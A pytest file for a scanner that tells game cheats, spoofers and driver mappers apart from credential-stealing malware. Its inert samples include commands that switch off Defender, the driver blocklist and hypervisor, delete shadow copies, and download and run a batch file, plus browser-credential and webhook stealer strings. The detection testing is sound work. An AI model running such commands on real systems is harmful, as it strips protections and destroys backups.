"""Tools that are risky by nature: "is it malware?" and "what does it do, even when it steals nothing?" are two answers.

The answers written here are a floor. A case may be added, never made softer: the continuous integration also runs
the version of this file that came with the last release against the new code.

The samples are inert: a few words in a text or behind an empty program, and addresses that cannot exist.
"""

import argparse
import json
import shutil

import pytest

import check
from route import commands, files, learning, projects, rules, sources, system, traces
from route import run as runner
from route.case import NOTE, PROOF, SERIOUS, Case, Verdict
from route.report import page, summary
from web import FakeWeb

SPOOFER = """@echo off
title HWID Spoofer
reg add "HKLM\\SOFTWARE\\Microsoft\\Cryptography" /v MachineGuid /t REG_SZ /d 11111111-2222-3333-4444-555555555555 /f
reg add "HKLM\\SYSTEM\\CurrentControlSet\\Control\\IDConfigDB\\Hardware Profiles\\0001" /v HwProfileGuid /t REG_SZ /d x /f
"""
MANAGER = """@echo off
reg add "HKLM\\SYSTEM\\CurrentControlSet\\Control\\CI\\Config" /v VulnerableDriverBlocklistEnable /t REG_DWORD /d 0 /f
bcdedit /set hypervisorlaunchtype off
sc stop vgc
"""
CHEAT = ["Aimbot", "Triggerbot", "Box ESP", "No Recoil", "EasyAntiCheat.sys"]
MAPPER = ["\\\\.\\Nal", "iqvw64e.sys", "[+] Driver mapped"]
STEALER = ["\\User Data\\Default\\Login Data", "key4.db", "https://discord.com/api/webhooks/1/x"]


@pytest.fixture
def case(tmp_path, monkeypatch):
    monkeypatch.setenv("WHATWILLRUN_HOME", str(tmp_path / "home"))
    monkeypatch.setenv("CLAUDE_CODE_SESSION_ID", "talk")
    monkeypatch.setattr(sources, "key", lambda name: "")
    monkeypatch.setattr(sources, "token", lambda: "")
    monkeypatch.setattr(files, "key", lambda name: "")
    monkeypatch.setattr(files, "second_opinion", lambda web, print_: (0, 16, "2026-01-01"))
    monkeypatch.setattr(files, "registry_share", lambda web, print_: 0)
    monkeypatch.setattr(system, "scan", lambda path: ("clean", [], runner.Ran(0)))
    monkeypatch.setattr(system, "signatures", lambda paths, folder: {})
    monkeypatch.setattr(rules, "yara", lambda tool, items: (1, [], []))
    monkeypatch.setattr(commands, "Fetcher", FakeWeb)
    return Case.open("x", "file", "x", "en")


def look(case, tmp_path, name, content):
    """The whole route of a file, without any network."""
    data = content.encode() if isinstance(content, str) else b"MZ" + b"\0" * 64 + "\0".join(content).encode()
    (tmp_path / name).write_bytes(data)
    route = files.FileRoute(case, quick=True, web=FakeWeb())
    route.follow(tmp_path / name)
    route.close()
    return case


def words(case, lines, source=False):
    """Only what the list of traces says of these words."""
    found = {"a.exe": [vars(one) for one in traces.look(lines)]}
    rules.judge_traces(
        case, case.plan("t", "read", "", ""), found, source=frozenset({"a.exe"} if source else ())
    )
    return case


def told(case):
    return case.as_dict()["nature"]


# Two answers


def test_a_spoofer_is_risky_by_nature_and_not_called_malware(case, tmp_path):
    look(case, tmp_path, "spoofer.bat", SPOOFER)
    assert case.verdict.answer == "check", case.findings
    assert told(case)["malware"] in ("none", "unsettled")
    assert "identity" in [one["id"] for one in told(case)["effects"]]
    assert "ban" in told(case)["warning"]


def test_a_script_that_cuts_the_protections(case, tmp_path):
    look(case, tmp_path, "manager.bat", MANAGER)
    assert case.verdict.answer in ("check", "stop")
    assert {"protections", "game"} <= {one["id"] for one in told(case)["effects"]}


@pytest.mark.parametrize(("lines", "effect"), [
    (CHEAT, "game"), (MAPPER, "driver"), (["HWID Spoofer v2", "Volume serial spoofed"], "identity"),
    (["Please disable Secure Boot and TPM", *CHEAT], "boot"), (["sc stop vgk", "taskkill /f /im vgtray.exe"], "game"),
    (["Set-MpPreference -DisableRealtimeMonitoring $true", *CHEAT], "antivirus"),
])  # fmt: skip
def test_what_it_does_to_the_computer_is_said_apart(case, lines, effect):
    words(case, lines)
    assert rules.decide(case, [], []).answer == "check", case.findings
    assert effect in [one["id"] for one in told(case)["effects"]]
    assert told(case)["malware"] == "none"


def test_a_cheat_that_steals_is_malware_too(case):
    words(case, [*CHEAT, *STEALER])
    assert rules.decide(case, [], []).answer == "stop"
    assert told(case)["malware"] == "found" and "secrets" in told(case)["why"]
    assert [one["id"] for one in told(case)["effects"]] == ["game"]


def test_one_sign_of_theft_in_a_cheat_is_stop(case):
    words(case, [*CHEAT, "https://discord.com/api/webhooks/1/x"])
    assert rules.decide(case, [], []).answer == "stop"
    assert told(case)["malware"] == "signs"


def test_what_cannot_be_read_is_never_called_clean(case):
    words(case, CHEAT)
    assert rules.decide(case, [], ["a.exe"]).answer == "check"
    assert told(case)["malware"] == "unsettled"
    text = page(case) + summary(case)
    assert "a part could not be read" in text and "is safe" not in text


def test_several_risks_of_nature_do_not_make_a_malware(case):
    words(case, [*CHEAT, *MAPPER, "HWID Spoofer"])
    assert rules.decide(case, [], []).answer == "check"


def test_what_gave_stop_before_still_gives_stop(case):
    """An unsigned driver and an antivirus switched off are two serious signs, whatever the tool calls itself."""
    words(case, ["Set-MpPreference -DisableRealtimeMonitoring $true", *CHEAT])
    case.find(SERIOUS, "kernel", "Driver without a signature", nature="driver")
    assert rules.decide(case, [], []).answer == "stop"
    assert told(case)["malware"] == "none"


def test_erased_backups_stay_a_sign_of_malware(case):
    words(case, [*CHEAT, "vssadmin delete shadows /all", "bcdedit /set testsigning on"])
    assert rules.decide(case, [], []).answer == "stop"
    assert told(case)["malware"] == "signs" and "protections" in [one["id"] for one in told(case)["effects"]]


@pytest.mark.parametrize(("texts", "state"), [
    (["37 of 65 engines distrust it, without saying what it would do", "23 % of the engines of Team Cymru distrust it"], "unsettled"),
    (["4 engines, each on its own, say that it is a stealer (RedLine Stealer)", "5 of the 16 engines distrust it"], "found"),
    (["40 of 66 engines distrust it, without saying what it would do"], "unsettled"),
    (["37 of 65 engines distrust it", "MalwareBazaar keeps it under the name of a malware: RedLineStealer"], "found"),
    (["37 of 65 engines distrust it", "MalwareBazaar keeps it under the name of a malware: HackTool"], "unsettled"),
])  # fmt: skip
def test_the_name_that_the_engines_give(case, texts, state):
    """A cheat that engines distrust is not a stealer for that. Only a name that tells a harm makes it one."""
    words(case, CHEAT)
    step = case.plan("virustotal", "known", "?", "VirusTotal")
    for text in texts:
        proof = "say that" in text or "under the name" in text
        case.find(PROOF if proof else SERIOUS, "reputation", text, step, counted=not proof)
    named = any("under the name" in text or "say that" in text for text in texts)
    assert rules.decide(case, [], []).answer == ("stop" if named else "check")
    assert told(case)["malware"] == state


# Ordinary things


@pytest.mark.parametrize("lines", [
    ["The volume has changed", "Serial number changed", "Disk spooler"], ["EasyAntiCheat_EOS.sys"], ["WinRing0x64.sys", "CPU temperature"],
    ["To boot this key, disable Secure Boot"], ["--spoof-mac <mac address>: Spoof your MAC address"], ["Stop cheating!", "Anti-cheat enabled"],
    ["reg query HKLM\\SOFTWARE\\Microsoft\\Cryptography /v MachineGuid"], ["VulnerableDriverBlocklistEnable /t REG_DWORD /d 1"],
    ["Aimbot detection for game servers"],
])  # fmt: skip
def test_ordinary_words_are_not_a_cheat(case, lines):
    words(case, lines)
    assert rules.decide(case, [], []).answer == "nothing_found", case.findings
    assert told(case) is None


def test_the_list_of_dangerous_drivers_is_not_the_check_of_signatures(case):
    words(
        case,
        [
            'reg add "HKLM\\SYSTEM\\CurrentControlSet\\Control\\CI\\Config" /v VulnerableDriverBlocklistEnable /d 0'
        ],
    )
    text = " ".join(found.text for found in case.findings)
    assert "vulnerable drivers allowed" in text and "unsigned" not in text


# Commands and projects


def test_a_command_that_brings_a_spoofer(case, monkeypatch):
    web = FakeWeb({"https://a.example/s.bat": SPOOFER})
    monkeypatch.setattr(commands, "Fetcher", lambda *a, **k: web)
    monkeypatch.setattr(commands, "_hosts", lambda case, report: None)
    commands.follow(case, commands.recognise("curl -o s.bat https://a.example/s.bat && s.bat"))
    assert case.verdict.answer != "nothing_found"
    assert "identity" in [one["id"] for one in told(case)["effects"]]


@pytest.mark.parametrize("text", [
    "# Phantom\nFree undetected HWID spoofer for Windows", "# rust-external\nAn external cheat for Rust: aimbot, ESP", "# mapper\nA driver mapper based on kdmapper",
])  # fmt: skip
def test_a_project_that_says_what_it_is(case, tmp_path, text):
    (tmp_path / "p").mkdir()
    (tmp_path / "p" / "README.md").write_text(text)
    (tmp_path / "p" / "main.cpp").write_text("int main() { return 0; }")
    route = projects.ProjectRoute(case, quick=True, web=FakeWeb())
    route.follow_project(commands.Target("folder", str(tmp_path / "p"), "p"))
    route.finish()
    assert case.verdict.answer == "check" and told(case)["warning"]


@pytest.mark.parametrize("text", [
    "# guard\nAn anti-cheat for game servers: detects aimbot and wallhack", "# sheets\nCheat sheets for git and vim", "# life\nA list of life hacks",
])  # fmt: skip
def test_a_project_that_is_something_else(case, tmp_path, text):
    (tmp_path / "p").mkdir()
    (tmp_path / "p" / "README.md").write_text(text)
    route = projects.ProjectRoute(case, quick=True, web=FakeWeb())
    route.follow_project(commands.Target("folder", str(tmp_path / "p"), "p"))
    route.finish()
    assert case.verdict.answer == "nothing_found" and told(case) is None


# Nothing makes these answers softer


def given(case, *said, **more):
    base = {"link": "", "weight": None, "family": "reading", "nature": None, "sample": None, "name": False}
    return argparse.Namespace(words=list(said), case=case.folder, **(base | more))


def test_no_explanation_sets_a_nature_aside(case, capsys):
    words(case, ["Set-MpPreference -DisableRealtimeMonitoring $true", *CHEAT])
    case.gap("a.exe: its real code is locked", unread=True)
    case.save()
    for number in range(1, len(case.findings) + len(case.gaps) + 1):
        assert check._explain(given(case, str(number), "it is normal for a cheat")) == 3
    again = Case.load(case.folder)
    assert not any(one.explained for one in [*again.findings, *again.gaps])
    for one in again.findings:  # not even when it is written by hand in the file of the check
        one.explained = "normal here"
    assert rules.decide(again, [], []).answer == "check"


def test_the_check_cannot_be_closed_as_nothing_found(case):
    words(case, CHEAT)
    case.step("t").state = "done"
    case.save()
    assert check._verdict(given(case, "nothing_found", "no virus", "")) == 3
    assert check._verdict(given(case, "check", "no sign of theft, but it is a cheat", "")) == 0


def test_claude_can_say_what_it_is_and_never_the_contrary(case):
    case.plan("claims", "judge", "?", "Claude").state = "yours"
    case.save()
    assert (
        check._did(given(case, "claims", "It changes the serial numbers of the PC", nature="identity")) == 0
    )
    again = Case.load(case.folder)
    assert rules.decide(again, [], []).answer == "check" and told(again)["warning"]


def test_nothing_is_learned_that_would_soften_it(case):
    words(case, CHEAT)
    case.close(Verdict("check", "a cheat", "claude"))
    assert learning.remember(case) == []
    assert check._wrong(given(case, "nothing_found", "it works very well")) == 3
    assert learning.lessons() == []
    assert check._wrong(given(case, "stop", "it stole my account")) == 0


def test_a_learned_rule_counts_as_a_sign_of_malware(case):
    words(case, CHEAT)
    case.find(SERIOUS, "learned", "risky by nature only, nothing to see")
    assert rules.decide(case, [], []).answer == "stop" and told(case)["malware"] == "signs"


# Words are not acts

TABLE = [
    '{"aimbot":"targeting controller","wallhack":"visibility layer","no recoil":"stability"}'
]  # seen in a program that is no cheat


@pytest.mark.parametrize(("lines", "sure"), [
    (CHEAT, False), (TABLE, False), (["HWID Spoofer v2", "Volume serial spoofed"], False), (["[+] Driver mapped"], False),
    (["sc stop vgk", *CHEAT], True), (SPOOFER.splitlines(), True),
])  # fmt: skip
def test_an_effect_known_only_from_words_is_said_to_be_confirmed(case, lines, sure):
    words(case, lines)
    effects = [one["text"] for one in told(case)["effects"] if one["id"] in ("game", "identity", "driver")]
    assert effects and all(("to be confirmed" in one) != sure for one in effects), effects


def numbers(case, *families):
    return [str(n) for n, one in enumerate(case.findings, 1) if one.family in families and one.nature]


@pytest.mark.parametrize("lines", [
    TABLE, CHEAT, MAPPER, ["HWID Spoofer v2"], [*CHEAT, *MAPPER], [*CHEAT, "https://discord.com/api/webhooks/1/x"], [*CHEAT, *STEALER],
    ["Set-MpPreference -DisableRealtimeMonitoring $true", *CHEAT], ["Please disable Secure Boot and TPM", *CHEAT],
    ["vssadmin delete shadows /all", *CHEAT], ["powershell -w hidden -enc AAAAAAAAAAAAAAAAAAAAAAAAAAAA", *TABLE],
])  # fmt: skip
def test_saying_that_they_are_only_words_changes_the_label_and_never_the_answer(case, tmp_path, lines):
    words(case, lines)
    case.gap("a.exe: its real code is locked", unread=True)
    case.step("t").state = "done"
    case.save()
    twin = tmp_path / "twin"
    shutil.copytree(case.folder, twin)
    before = rules.decide(case, [], []).answer
    for number in numbers(case, "game", "identity", "mapper"):
        assert check._words(given(case, number, "a table of replacements, app.js line 12")) == 0
        case = Case.load(case.folder)
    assert rules.decide(case, [], []).answer == before != "nothing_found"
    assert not numbers(case, "game", "identity", "mapper")
    after = []
    for folder in (twin, case.folder):  # and it opens no door to the other ones
        for number in range(1, len(case.findings) + len(case.gaps) + 1):
            check._explain(given(Case.load(folder), str(number), "normal here"))
        after.append(rules.decide(Case.load(folder), [], []).answer)
    assert after[0] == after[1] != "nothing_found"
    case = Case.load(case.folder)
    case.save()
    assert check._verdict(given(case, "nothing_found", "only words", "")) == 3


def test_a_table_of_words_is_no_longer_called_a_cheat(case):
    words(case, TABLE)
    case.save()
    for number in numbers(case, "game"):
        assert check._words(given(case, number, "a table of replacements, app.js line 12")) == 0
    again = Case.load(case.folder)
    text = page(again) + summary(again)
    assert told(again) is None and "ban" not in text.split()
    assert "a table of replacements, app.js line 12" in page(again)
    again.close(rules.decide(again, [], []))
    learning.remember(again)
    assert [one["type"] for one in learning.lessons()] == ["noise"]  # so that the rule gets better


def test_an_act_is_not_a_word(case):
    """What it does, what it says of itself and what Claude confirmed cannot be called words."""
    words(case, ["sc stop vgk", *CHEAT, *SPOOFER.splitlines()])
    case.find(SERIOUS, "game", "It says it itself: a free cheat", nature="game")
    case.find(PROOF, "secrets", "Looks at the secrets of: Chrome")
    case.save()
    for number in range(1, len(case.findings) + 1):
        assert check._words(given(case, str(number), "only words")) == 3
    assert check._words(given(case, "99", "only words")) == check._words(given(case, "1")) == 3


# Other tools that cost something without stealing


@pytest.mark.parametrize(("nature", "word"), [("licence", "updates"), ("accounts", "account"), ("connection", "connection")])  # fmt: skip
def test_a_cheat_is_only_one_of_them(case, nature, word):
    case.plan("claims", "judge", "?", "Claude").state = "yours"
    case.save()
    assert check._did(given(case, "claims", "What it does, and where it is written", nature=nature)) == 0
    again = Case.load(case.folder)
    assert rules.decide(again, [], []).answer == "check" and told(again)["malware"] == "none"
    assert [one["id"] for one in told(again)["effects"]] == [nature]
    assert word in told(again)["warning"] and "ban" not in told(again)["warning"].split()
    assert check._explain(given(again, "1", "normal for such a tool")) == 3
    assert check._verdict(given(again, "nothing_found", "it steals nothing", "")) == 3


# What people see


def test_the_panel_and_the_report_keep_the_two_answers_apart(case, tmp_path):
    words(case, [*CHEAT, *MAPPER])
    case.find(PROOF, "reputation", "30 of 70 engines report it (redline)")
    case.verdict = rules.decide(case, [], [])
    case.save()
    live = json.loads((tmp_path / "home" / "live" / "talk.json").read_text("utf-8"))
    assert [one["text"] for one in live["found"]] == ["30 of 70 engines report it (redline)"]
    assert live["nature"]["malware"] == "found" and len(live["nature"]["effects"]) == 2
    text = page(case)
    assert (
        text.index("Is it malware?")
        < text.index("What it does to the computer")
        < text.index("Not recommended")
    )


def test_an_ordinary_check_shows_nothing_of_this(case):
    case.find(NOTE, "kernel", "It can load a driver", nature="driver")
    assert told(case) is None and "What it does to the computer" not in page(case)
